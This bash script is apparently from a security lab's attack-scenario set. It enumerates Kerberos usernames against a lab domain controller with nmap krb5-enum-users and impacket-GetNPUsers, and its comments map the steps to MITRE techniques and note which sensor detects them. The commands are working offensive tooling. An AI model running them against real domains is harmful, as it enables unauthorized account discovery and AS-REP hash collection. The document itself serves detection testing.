#!/bin/bash
# Phase 5 follow-up: Kerberos user enumeration from KALI01, no credentials needed.
#   T1589.002 Gather Victim Identity: usernames;  T1087.002 Account Discovery: Domain Account
# An AS-REQ for a name that does not exist gets KRB-ERROR 6 (KDC_ERR_C_PRINCIPAL_UNKNOWN), an
# existing one gets 25 (preauth required) or an AS-REP. The DC writes no Security event for the
# unknown names, so only the network sensor (Suricata sid 1000510 on FW01) sees this.
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/10-kerberos-userenum.sh
set -u
cd /tmp
printf '%s\n' administrator j.smith a.nguyen helpdesk backup sqladmin svc_web test.user \
    it.helpdesk temp.contractor svc_sql m.tran > enum-users.txt
echo "== start $(date -u +%FT%TZ)"
echo "== nmap krb5-enum-users (TCP 88)"
nmap -Pn -p 88 --script krb5-enum-users \
    --script-args krb5-enum-users.realm=SOCLAB.INTERNAL,userdb=/tmp/enum-users.txt 10.10.10.10 \
    | grep -E "\||88/tcp"
echo "== impacket-GetNPUsers, same list"
impacket-GetNPUsers soclab.internal/ -dc-ip 10.10.10.10 -usersfile enum-users.txt -no-pass \
    </dev/null 2>&1 | grep -vE "^Impacket|^$" | sed -E 's/\$krb5asrep\$.{20}.*/$krb5asrep$<hash>/' | sort | uniq -c
rm -f enum-users.txt
echo "== end $(date -u +%FT%TZ)"
